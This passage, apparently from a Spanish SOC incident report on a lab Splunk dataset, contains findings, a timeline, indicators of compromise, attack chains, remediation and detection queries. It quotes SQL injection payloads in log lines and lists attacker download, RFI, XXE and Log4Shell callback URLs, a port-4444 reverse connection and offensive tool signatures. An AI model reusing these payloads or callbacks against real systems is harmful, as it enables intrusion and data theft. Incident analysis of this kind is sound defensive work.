![ATT-12 – RFI bloqueado](evidencias/ATT-12.png)

</details>

### [ATT-13] Intentos de SQL Injection sin datos devueltos

| | |
|---|---|
| **Estado** | Sin datos devueltos |
| **Servicio objetivo** | Apache (10.10.20.15:443), `/search?q=` |
| **Origen (IP / User-Agent)** | 203.0.113.111 / Mozilla/5.0, sqlmap/1.8 |
| **Ventana temporal** | 08:11:01 – 08:11:07 UTC |

**Justificación de ausencia de impacto.** Todas las pruebas (comilla simple, `OR 1=1`, `UNION SELECT`, `SLEEP(5)`) devolvieron HTTP 500 de 921 bytes. No hay respuestas con contenido anómalo, aunque los errores 500 confirman que el parámetro llega a la base de datos sin sanear (ver recomendaciones sobre INC-02).

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="203.0.113.111"
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status bytes user_agent event
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:11:01Z apache 10.10.20.15:443 203.0.113.111 "GET /search?q=%27 HTTP/1.1" 500 921 "-" "Mozilla/5.0"
2026-12-10T08:11:04Z app SECURITY source=203.0.113.111 event=SQLI parameter=q
2026-12-10T08:11:06Z apache 10.10.20.15:443 203.0.113.111 "GET /search?q=%27%20UNION%20SELECT%201%2C2%2C3-- HTTP/1.1" 500 921 "-" "sqlmap/1.8"
```

<details>
<summary>Ver captura de evidencia de ATT-13</summary>

![ATT-13 – SQLi sin datos devueltos](evidencias/ATT-13.png)

</details>

---

## 3.3 Falsos positivos (actividad legítima)

### [FP-01] Actividad administrativa interna de `admin`

| | |
|---|---|
| **Estado** | Descartado (pendiente de confirmar el ticket de cambio) |
| **Servicio** | Apache / aplicación web (10.10.20.15:443) |
| **Origen** | 192.168.10.10 / `admin` |

**Motivo de la alerta inicial.** Acciones administrativas sensibles (`export_users`, `change_settings`, `create_user`) idénticas a las ejecutadas por el atacante en INC-05.

**Evidencia de descarte.** Proceden de la IP interna corporativa 192.168.10.10, con autenticación correcta a la primera (sin fallos previos) y en un patrón distinto al del atacante (sesiones a las 08:20, 08:32, 08:42 y 08:54; sin cambios de IP ni de User-Agent). **Condición:** la acción `create_user` de las 08:54 y las exportaciones deben contrastarse con un cambio autorizado; si no existe, habría que reclasificar.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="192.168.10.10"
| table _time svc uri status user action result
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:20:01Z app AUTH user=admin source=192.168.10.10 result=SUCCESS method=password
2026-12-10T08:42:03Z app ADMIN action=export_users source=192.168.10.10 result=SUCCESS
2026-12-10T08:54:03Z app ADMIN action=create_user source=192.168.10.10 result=SUCCESS
```

<details>
<summary>Ver captura de evidencia de FP-01</summary>

![FP-01 – Administración interna](evidencias/FP-01.png)

</details>

### [FP-02] Búsqueda legítima que dispara la firma SQLi (`select chair union jack`)

| | |
|---|---|
| **Estado** | Descartado |
| **Servicio** | Apache (10.10.20.15:443) |
| **Origen** | 192.168.10.57 / usuario `ana` |

**Motivo de la alerta inicial.** Evento `SECURITY event=SQLI` con severidad `LOW`.

**Evidencia de descarte.** La usuaria interna `ana` buscó productos reales (`q=select chair union jack`); la regla se activó por las palabras `select` y `union` en lenguaje natural. La respuesta fue normal (HTTP 200, 6.122 bytes, igual que otras búsquedas) y la sesión de `ana` es consistente con su actividad habitual.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="192.168.10.57" (severity=LOW OR uri="/search*")
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status event pattern severity
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:10:04Z apache 10.10.20.15:443 192.168.10.57 "GET /search?q=select%20chair%20union%20jack HTTP/1.1" 200 6122 "-" "Mozilla/5.0"
2026-12-10T09:10:05Z app SECURITY source=192.168.10.57 event=SQLI parameter=q pattern="select ... union" severity=LOW
```

<details>
<summary>Ver captura de evidencia de FP-02</summary>

![FP-02 – Búsqueda legítima](evidencias/FP-02.png)

</details>

### [FP-03] Errores de contraseña de `pedro` y `manuel`

| | |
|---|---|
| **Estado** | Descartado |
| **Servicio** | Apache / autenticación (10.10.20.15:443) |
| **Origen** | 192.168.10.180 (`manuel`), 192.168.10.132 (`pedro`) |

**Motivo de la alerta inicial.** Fallos de autenticación (HTTP 401) y bloqueo de cuenta (`result=LOCKED`) en el caso de `pedro`.

**Evidencia de descarte.** Ambos usuarios operan desde sus IP internas habituales. `manuel` falló una vez y acertó 4 segundos después. `pedro` falló una vez a las 08:23 y acertó a la siguiente; a las 09:49 encadenó 5 fallos hasta el bloqueo de 900 s desde la misma IP interna. **Matiz:** esos 5 fallos están separados por exactamente 5 segundos, una cadencia regular, y `pedro` figuraba además entre los usuarios objetivo del *password spraying* de INC-13 (09:40:52). Es compatible con un cliente que reintenta con una contraseña antigua o guardada, pero se recomienda confirmarlo con el usuario.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search svc=app user IN ("pedro","manuel")
| table _time src_ip user result reason duration
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T08:39:05Z app AUTH user=manuel source=192.168.10.180 result=FAIL reason=invalid_password
2026-12-10T08:39:09Z app AUTH user=manuel source=192.168.10.180 result=SUCCESS method=password
2026-12-10T09:49:27Z app AUTH user=pedro source=192.168.10.132 result=LOCKED reason=max_attempts duration=900s
```

<details>
<summary>Ver capturas de evidencia de FP-03 (2)</summary>

![FP-03 – Fallos de pedro y manuel](evidencias/FP-03.png)

![FP-03 – Intervalos entre los fallos de pedro](evidencias/FP-03_b.png)

</details>

### [FP-04] Escaneo de vulnerabilidades autorizado (OpenVAS, ticket SEC-2041)

| | |
|---|---|
| **Estado** | Descartado |
| **Servicio** | Apache (10.10.20.15:443) |
| **Origen** | 192.168.10.5 / Mozilla/5.0 (compatible; OpenVAS-VT 22.4) |

**Motivo de la alerta inicial.** Peticiones a `/.env`, `/admin`, `/products?id=1'`, `/phpinfo.php` y `/.git/HEAD`.

**Evidencia de descarte.** El propio registro de seguridad identifica la herramienta y el ticket de autorización (SEC-2041), y el origen es la IP interna del escáner.

**Consulta (SPL):**

```spl
index=soc_lab | `soc_base` | search src_ip="192.168.10.5"
| eval uri_dec=urldecode(uri)
| table _time svc uri_dec status user_agent event tool note
| sort 0 _time
```

**Evidencia literal:**

```text
2026-12-10T09:51:09Z app SECURITY source=192.168.10.5 event=SCANNER_DETECTED tool=OpenVAS note="authorized vulnerability scan ticket SEC-2041"
```

<details>
<summary>Ver captura de evidencia de FP-04</summary>

![FP-04 – Escaneo OpenVAS autorizado](evidencias/FP-04.png)

</details>

---

# 4. Línea temporal (timeline)

Todas las horas son del 2026-12-10, en UTC.

| Hora (UTC) | Servicio | IP origen | Evento | Clasificación | Ref. |
|---|---|---|---|---|---|
| 08:02:26 | Apache / app | 172.16.50.21 | Fuerza bruta exitosa contra `admin` | Ataque | INC-01 |
| 08:03:04 | Apache | 203.0.113.41 | Sondeo de archivos sensibles (`/.env`, `/.git`) | Intento | ATT-01 |
| 08:04:01 | Apache / app | 203.0.113.52 | SQL Injection en `/products?id=` | Ataque | INC-02 |
| 08:05:03 | Nginx / app | 203.0.113.60 | XSS en `/search` y `/profile` | Ataque | INC-03 |
| 08:06:01 | Apache / app | 203.0.113.71 | Path traversal bloqueado | Intento | ATT-02 |
| 08:08:01 | Nginx / Apache | 203.0.113.90 | Escaneos automatizados (Nmap, gobuster, Nikto, masscan) | Intento | ATT-03 |
| 08:09:10 | Apache | 203.0.113.101 | `/api/users` devuelve HTTP 200 a gobuster | Ataque (exposición) | INC-19 |
| 08:11:01 | Apache / app | 203.0.113.111 | SQLi sin datos devueltos (HTTP 500) | Intento | ATT-13 |
| 08:12:15 | Nginx / app | 203.0.113.120 | Fuerza bruta exitosa contra `administrator` | Ataque | INC-17 |
| 08:18:10 | Nginx / app | 192.168.10.120 | Enumeración secuencial de usuarios (BOLA) | Ataque | INC-04 |
| 08:19:02 | Apache / app | 203.0.113.160 | Sondeo de métodos HTTP (TRACE, PUT, DELETE) | Intento | ATT-04 |
| 08:20:01 | App / Apache | 192.168.10.10 | Actividad administrativa interna (hasta 08:54) | Falso positivo | FP-01 |
| 08:21:11 | Apache / app | 203.0.113.170 | Fuerza bruta exitosa contra `guest` | Ataque | INC-18 |
| 08:24:01 | Apache / app | 203.0.113.190 | SQLi con sqlmap en `/search` | Ataque | INC-02 |
| 08:31:01 | Apache / app | 203.0.113.230 | SQLi en `/api/user` | Ataque | INC-02 |
| 08:34:14 | Nginx / app | 203.0.113.250 | Fuerza bruta con Hydra y acceso como `admin` | Ataque | INC-05 |
| 08:39:05 | Apache / app | 192.168.10.180 | Fallo y acierto de contraseña de `manuel` | Falso positivo | FP-03 |
| 08:45:01 | Apache / app | 203.0.113.250 | Hydra bloqueado por *rate limit* | Intento | ATT-05 |
| 08:52:07 | Nginx / app | 192.168.10.210 | Enumeración de pedidos (BOLA) | Ataque | INC-04 |
| 08:55:05 | Apache / app | 203.0.113.52 | SQLi, alerta `CRITICAL` | Ataque | INC-02 |
| 09:00:08 | Apache / app | 198.51.100.14 | Inyección de comandos en `/tools/ping` | Ataque | INC-06 |
| 09:03:06 | Nginx / app | 203.0.113.17 | SSRF hacia metadatos cloud y `127.0.0.1:8080` | Ataque | INC-07 |
| 09:05:01 | Apache / Nginx | 198.51.100.23 | Log4Shell y Shellshock sin impacto observado | Intento | ATT-06 |
| 09:08:04 | Apache / app | 203.0.113.44 | SSTI en `/greeting` (`config.items()`) | Ataque | INC-08 |
| 09:10:04 | Apache / app | 192.168.10.57 | Búsqueda legítima `select chair union jack` | Falso positivo | FP-02 |
| 09:12:01 | Nginx / app | 203.0.113.55 | XXE y deserialización (resultado no concluyente) | Intento | ATT-07 |
| 09:14:04 | Nginx / app | 198.51.100.31 | Bypass de login por NoSQL Injection (`admin`) | Ataque | INC-09 |
| 09:16:18 | Apache / app | 198.51.100.77 | Credential stuffing exitoso (`marta`, `raul`) | Ataque | INC-10 |
| 09:18:20 | SSHD / app | 203.0.113.66 | Acceso SSH como `root` tras fuerza bruta | Ataque | INC-11 |
| 09:20:01 | Firewall | 198.51.100.88 | Escaneo de 16 puertos bloqueado (DROP) | Intento | ATT-08 |
| 09:24:08 | Apache / firewall | 203.0.113.77 | Webshell `avatar.php.jpg` y conexión saliente al 4444 | Ataque | INC-12 |
| 09:27:02 | Nginx / app | 203.0.113.88 | Manipulación de JWT rechazada | Intento | ATT-09 |
| 09:29:02 | Apache / app | 203.0.113.99 | Open redirect (funcional) y CRLF (bloqueado) | Intento | ATT-10 |
| 09:31:01 | Nginx / app | 198.51.100.120 | Ráfaga de peticiones limitada (429) | Intento | ATT-11 |
| 09:34:08 | Nginx / app | 203.0.113.250 | Exportación de 48.210 usuarios | Ataque | INC-05 |
| 09:34:14 | Nginx / app | 203.0.113.250 | Creación de la cuenta backdoor `support_svc` | Ataque | INC-05 |
| 09:34:18 | Nginx / app | 203.0.113.250 | Auditoría deshabilitada (`audit_log=disabled`) | Ataque | INC-05 |
| 09:38:18 | Nginx / app | 203.0.113.170 | Enumeración de pedidos ajenos con `guest` | Ataque | INC-04 |
| 09:40:27 | Apache / app | 198.51.100.142 | Password spraying exitoso (`sofia`) | Ataque | INC-13 |
| 09:45:07 | Nginx / app | 198.51.100.142 | Descarga anómala de 2,48 MB de reportes | Ataque | INC-13 |
| 09:47:49 | App / Apache | 203.0.113.199 | Acceso a `juan` por fatiga MFA | Ataque | INC-14 |
| 09:49:02 | Apache / app | 192.168.10.132 | Fallos de `pedro` y bloqueo de cuenta | Falso positivo | FP-03 |
| 09:51:01 | Apache / app | 192.168.10.5 | Escaneo OpenVAS autorizado (SEC-2041) | Falso positivo | FP-04 |
| 09:53:01 | Apache / app | 203.0.113.211 | Path traversal con doble codificación y LFI | Ataque | INC-15 |
| 09:53:07 | Apache / app | 203.0.113.211 | RFI bloqueado | Intento | ATT-12 |
| 09:55:08 | Apache / app | 198.51.100.250 | Purga de logs con `support_svc` | Ataque | INC-16 |

---

# 5. Indicadores de compromiso (IoC)

## 5.1 Direcciones IP

| Tipo | Valor | Contexto | Acción sugerida |
|---|---|---|---|
| IP | 203.0.113.250 | Hydra, toma de control de `admin`, exportación de datos y creación del backdoor (INC-05, ATT-05) | Bloquear en el firewall perimetral |
| IP | 198.51.100.250 | Uso de `support_svc` y purga de logs (INC-16) | Bloquear en el firewall perimetral |
| IP | 203.0.113.77 | Webshell, descargas y destino de la conexión saliente al 4444 (INC-12) | Bloquear tráfico entrante y saliente |
| IP | 203.0.113.66 | Acceso SSH exitoso como `root` (INC-11) | Bloquear y restringir el puerto 22 |
| IP | 198.51.100.14 | Inyección de comandos y alojamiento de `x.sh` (INC-06) | Bloquear la IP y la URL |
| IP | 203.0.113.17 | SSRF a metadatos cloud (INC-07) | Bloquear |
| IP | 203.0.113.44 | SSTI (INC-08) | Bloquear |
| IP | 198.51.100.31 | Bypass NoSQL con token de `admin` (INC-09) | Bloquear |
| IP | 203.0.113.211 | Path traversal, LFI y RFI (INC-15, ATT-12) | Bloquear |
| IP | 203.0.113.52, 203.0.113.190, 203.0.113.230 | Explotación de SQL Injection (INC-02) | Bloquear en WAF y firewall |
| IP | 198.51.100.77 | Credential stuffing (INC-10) | Bloquear |
| IP | 198.51.100.141, 198.51.100.142, 198.51.100.143 | Password spraying y exfiltración de reportes (INC-13) | Bloquear |
| IP | 203.0.113.199 | Fatiga MFA sobre `juan` (INC-14) | Bloquear |
| IP | 203.0.113.120 | Fuerza bruta exitosa contra `administrator` (INC-17) | Bloquear |
| IP | 203.0.113.170 | Fuerza bruta contra `guest` y BOLA de pedidos (INC-18, INC-04) | Bloquear |
| IP | 203.0.113.60, 203.0.113.130, 203.0.113.200, 203.0.113.240 | XSS (INC-03) | Bloquear en WAF |
| IP | 203.0.113.41, 203.0.113.220, 203.0.113.71, 203.0.113.150, 203.0.113.90, 203.0.113.101, 203.0.113.141, 203.0.113.160, 203.0.113.180, 203.0.113.210, 203.0.113.111 | Reconocimiento, escaneos y SQLi sin éxito (ATT-01 a ATT-04, ATT-13) | Monitorizar / bloquear |
| IP | 198.51.100.23, 203.0.113.33, 203.0.113.55, 203.0.113.88, 203.0.113.99, 198.51.100.88, 198.51.100.120 | Log4Shell, Shellshock, XXE, JWT, open redirect, escaneo de puertos y ráfaga (ATT-06 a ATT-11) | Monitorizar / bloquear |

## 5.2 Equipos internos a investigar (no bloquear sin análisis previo)

| Tipo | Valor | Contexto | Acción sugerida |
|---|---|---|---|
| IP interna | 172.16.50.21 | Fuerza bruta exitosa contra `admin` (INC-01) | Identificar el equipo, analizarlo y revisar accesos VPN |
| IP interna | 192.168.10.120, 192.168.10.210 | Enumeración secuencial de usuarios y pedidos (INC-04) | Identificar el equipo y el usuario, y analizarlos |

<details>
<summary>Ver captura de los equipos internos (INT-01)</summary>

![INT-01 – Actividad de los equipos internos señalados](evidencias/INT-01.png)

</details>

## 5.3 Cuentas, archivos, red y herramientas

| Tipo | Valor | Contexto | Acción sugerida |
|---|---|---|---|
| Usuario | `support_svc` | Cuenta backdoor con rol `admin` (INC-05, INC-16) | Eliminar inmediatamente |
| Usuario | `admin`, `administrator`, `root`, `guest`, `marta`, `raul`, `sofia`, `juan` | Cuentas comprometidas | Invalidar sesiones y forzar cambio de contraseña (y de MFA donde aplique) |
| Usuario | `laura`, `jorge`, `elena`, `ivan`, `diego`, `paula`, `nuria`, `oscar`, `carmen`, `alberto`, `pedro`, `maria`, `lucia`, `manuel`, `carlos` | Objetivos de credential stuffing y password spraying (INC-10, INC-13) | Forzar cambio de contraseña |
| Archivo | `/uploads/avatars/avatar.php.jpg` | Webshell PHP (INC-12) | Eliminar y analizar el host |
| Archivo | `/tmp/m` | Binario descargado en el servidor (INC-12) | Eliminar y analizar el host |
| URL | `http://203.0.113.77/m`, `http://198.51.100.14/x.sh` | Descarga del binario y del script (INC-12, INC-06) | Bloquear en proxy y DNS |
| URL | `http://203.0.113.55/evil.dtd`, `http://203.0.113.211/shell.txt`, `ldap://198.51.100.23:1389/a` | Recursos externos referenciados en XXE, RFI y Log4Shell (ATT-07, ATT-12, ATT-06) | Bloquear |
| Dominio | `payesw-login.example.net`, `evil.example.org` | Destinos del open redirect (ATT-10) | Bloquear |
| Puerto | TCP 4444 saliente hacia 203.0.113.77 | Conexión permitida por el firewall (INC-12) | Bloquear el tráfico saliente |
| Cadena | `password_hash_prefix=5f4dc` | Contraseña débil usada en el password spraying (INC-13) | Prohibir contraseñas comunes |
| User-Agent | `sqlmap/1.8`, `Hydra`, `gobuster/3.6`, `Gobuster/3.6`, `dirsearch/0.4`, `Nikto/2.5.0`, `masscan`, `Nmap Scripting Engine` | Herramientas ofensivas | Bloquear firmas en el WAF |
| Endpoint | `/tools/ping`, `/api/preview`, `/greeting`, `/profile/avatar`, `/products`, `/search`, `/api/user`, `/api/import`, `/api/users`, `/download`, `/page`, `/redirect`, `/api/auth/login` | Endpoints vulnerables | Corregir el código y restringir el acceso |

---

# 6. Cadenas de ataque y correlaciones

| Cadena | Eventos | Qué demuestra |
|---|---|---|
| **Toma de control administrativa** | INC-05 (08:34 acceso, 09:34 exportación, backdoor y auditoría off) → INC-16 (09:55 purga con `support_svc`) | Un único acceso inicial por fuerza bruta acabó en exfiltración, persistencia y borrado de huellas. |
| **Credenciales robadas → ejecución de código** | INC-10 (`marta`, 09:16) → INC-12 (`marta` desde otra IP, 09:24: webshell, RCE y conexión al 4444) | Las credenciales obtenidas por *credential stuffing* se reutilizaron para subir una webshell (inferencia por coincidencia de cuenta y tiempo). |
| **Acceso inicial → abuso de datos** | INC-18 (`guest`, 08:21) → INC-04 (pedidos ajenos, 09:38) | Una cuenta de bajo privilegio dio acceso a datos de otros clientes. |
| **Password spraying → exfiltración** | INC-13 (`sofia`, 09:40) → descarga de 2,48 MB y sesión concurrente | El atacante usó una contraseña común y evadió los umbrales de bloqueo repartiendo los intentos entre tres IP. |
| **Compromiso del servidor 10.10.20.15** | INC-11 (SSH `root`, 09:18) + INC-12 (webshell, 09:24) + INC-15 (LFI, 09:53) | El mismo host fue atacado por tres vías independientes en 35 minutos. |
| **Secretos expuestos** | INC-07 (rol IAM), INC-12 (`.env`), INC-15 (`config`), INC-08 (`config.items()`) | Varias vías llevaron a credenciales y configuración; hay que rotar todos los secretos. |
| **Controles inconsistentes** | ATT-05 (Apache bloquea a Hydra) frente a INC-05 (Nginx no) | La misma IP y herramienta fracasó en un servicio y triunfó en otro: faltan controles homogéneos. |
| **Tres accesos distintos a `admin`** | INC-01 (172.16.50.21), INC-05 (203.0.113.250), INC-09 (198.51.100.31) | La cuenta `admin` fue comprometida por tres vías independientes y no debe confiarse en ninguna sesión. |

---

# 7. Contención y recomendaciones

## 7.1 Acciones inmediatas (0–24 horas)

| # | Acción | Hallazgos |
|---|---|---|
| 1 | Aislar el servidor 10.10.20.15, preservar una imagen forense y reconstruirlo desde una base limpia. Revisar cron, `~/.ssh/authorized_keys`, usuarios y servicios del sistema. | INC-11, INC-12, INC-15 |
| 2 | Bloquear en el perímetro las IP del apartado 5.1 y cortar el tráfico saliente a 203.0.113.77:4444. | INC-05, INC-12, INC-16 |
| 3 | Eliminar la cuenta `support_svc`, la webshell `/uploads/avatars/avatar.php.jpg` y el binario `/tmp/m`. | INC-05, INC-12, INC-16 |
| 4 | Invalidar todas las sesiones, tokens JWT y de API. Restablecer las contraseñas de las cuentas comprometidas y de las objetivo de *credential stuffing* y *password spraying*. Restablecer el MFA de `juan`. | INC-01, INC-05, INC-09, INC-10, INC-11, INC-13, INC-14, INC-17, INC-18 |
| 5 | Rotar los secretos: `.env`, configuración de la aplicación, credenciales de base de datos y las asociadas al rol IAM (accedido por SSRF). | INC-07, INC-08, INC-12, INC-15 |
| 6 | Reactivar `audit_log` y reconstruir los registros purgados a partir de la copia en Splunk (verificar que contiene los eventos previos al borrado). | INC-05, INC-16 |
| 7 | Investigar los equipos internos 172.16.50.21, 192.168.10.120 y 192.168.10.210, y revisar los accesos VPN. | INC-01, INC-04 |
| 8 | Con el DPO o asesoría legal, valorar la notificación por la exportación de 48.210 usuarios (por ejemplo, art. 33 del RGPD, 72 horas, si aplica) y la comunicación a los afectados. | INC-05, INC-13 |

## 7.2 Corrección y endurecimiento (1–2 semanas)

| Área | Medida | Hallazgos |
|---|---|---|
| **Autenticación** | *Rate limiting* y bloqueo de cuentas homogéneos en todos los servicios (`/login` y `/api/auth/login` en Apache y Nginx). Política de contraseñas con lista de contraseñas prohibidas. Eliminar o reforzar `guest` y `administrator`. | INC-01, INC-05, INC-10, INC-13, INC-17, INC-18 |
| **MFA** | MFA resistente a la fatiga (coincidencia de números o FIDO2) y límite de notificaciones push por periodo. MFA obligatorio para cuentas administrativas. | INC-14 |
| **SSH** | `PermitRootLogin no`, autenticación solo por clave pública, restringir el puerto 22 a una red de administración. | INC-11 |
| **Inyección** | Consultas parametrizadas (SQLi), validación estricta de tipos JSON (NoSQLi con `$ne`), sin evaluación de plantillas con entrada del usuario (SSTI), sin llamadas directas al shell en `/tools/ping`, y deshabilitar entidades externas XML y la deserialización de objetos no confiables. | INC-02, INC-06, INC-08, INC-09, ATT-07, ATT-13 |
| **Archivos** | Validar tipo y contenido de las subidas, almacenar fuera del *webroot* y **deshabilitar la ejecución de PHP en `/uploads/`**. Canonicalizar las rutas tras decodificar completamente (evitar doble codificación) y desactivar los *wrappers* `php://`. | INC-12, INC-15, ATT-02, ATT-12 |
| **SSRF** | Lista blanca de dominios en `/api/preview`, bloqueo de rangos internos y de metadatos, y exigir IMDSv2 en AWS. | INC-07 |
| **Autorización** | Controles a nivel de objeto en `/api/users` y `/api/orders` (BOLA) y exigir autenticación en `/api/users`. | INC-04, INC-19 |
| **Navegador / XSS** | Codificación de salida, política CSP y atributos `HttpOnly`/`Secure` en las cookies. | INC-03 |
| **Redirecciones** | Validar el parámetro `url` de `/redirect` con lista blanca y rechazar saltos de línea. | ATT-10 |
| **Red** | Filtrado de salida (*egress*) por defecto: denegar todo salvo lo necesario, en particular el puerto 4444. | INC-12 |
| **WAF** | Reglas para las herramientas ofensivas del apartado 5.3. Ajustar la firma SQLi de baja severidad para no marcar búsquedas legítimas. | FP-02 |

## 7.3 Detección y medio plazo

- **Registro inmutable:** enviar los logs en tiempo real a un destino fuera del alcance de la aplicación (Splunk) para que una purga local no destruya la evidencia. Alertar si un origen deja de enviar eventos.
- **Alertas de correlación en Splunk** (consultas de partida, a validar en el entorno):

```spl
# 1. Auditoría deshabilitada o logs purgados
index=soc_lab (action=purge_logs OR (setting=audit_log value=disabled))

# 2. Cuenta administrativa creada
index=soc_lab action=create_user role=admin

# 3. Éxito de login tras 5 o más fallos desde la misma IP en 5 minutos
index=soc_lab | `soc_base` | search svc=app (result=FAIL OR result=SUCCESS)
| bin _time span=5m
| stats count(eval(result="FAIL")) as fallos, count(eval(result="SUCCESS")) as exitos by _time, src_ip
| where fallos>=5 AND exitos>=1

# 4. Conexión saliente permitida a puertos no habituales
index=soc_lab | `soc_base` | search svc=firewall "ALLOW" dport IN (4444,5555,1337,31337)

# 5. Descarga anómala frente a la línea base
index=soc_lab event=ANOMALOUS_DOWNLOAD

# 6. Escáner no autorizado (excluye el escáner OpenVAS del ticket SEC-2041)
index=soc_lab | `soc_base` | search event=SCANNER_DETECTED NOT (tool="OpenVAS" src_ip="192.168.10.5")
```

- **Excepciones controladas:** mantener una lista de escáneres y cambios autorizados (por ejemplo, SEC-2041) para suprimir falsos positivos como FP-04, sin silenciar el resto.
- **Revisión de cambios administrativos:** exigir ticket asociado a `create_user`, `export_users` y `change_settings`, y revisarlos periódicamente (FP-01).
- **Verificación:** repetir las pruebas de intrusión sobre los puntos corregidos para validar las correcciones.
- **Respuesta a incidentes:** formalizar un plan de respuesta y una guía de comunicación de brechas.

---

# Anexo A. Índice de evidencias gráficas

Las capturas se guardan en la carpeta `evidencias/` del repositorio con el nombre del hallazgo y se muestran en bloques desplegables dentro del informe. Cada captura muestra la consulta, el rango de tiempo y los resultados.

| Archivo | Contenido |
|---|---|
| `evidencias/GEN-01.png` … `GEN-05.png` | Verificaciones generales (hash y tamaño del fichero, eventos por servicio, ventana temporal, triaje y actividad en el tiempo) |
| `evidencias/INC-01.png` … `INC-19.png` | Captura principal de cada ataque confirmado |
| `evidencias/ATT-01.png` … `ATT-13.png` | Captura principal de cada intento fallido o bloqueado |
| `evidencias/FP-01.png` … `FP-04.png` | Captura principal de cada falso positivo |
| `evidencias/INT-01.png` | Actividad de los equipos internos señalados (sección 5.2) |
| `INC-01_b`, `INC-02_b`, `INC-04_b`, `INC-05_b`, `INC-05_c`, `INC-11_b`, `INC-12_b`, `INC-13_b`, `ATT-03_b`, `ATT-05_b`, `ATT-06_b`, `FP-03_b` | Capturas complementarias de los hallazgos correspondientes |
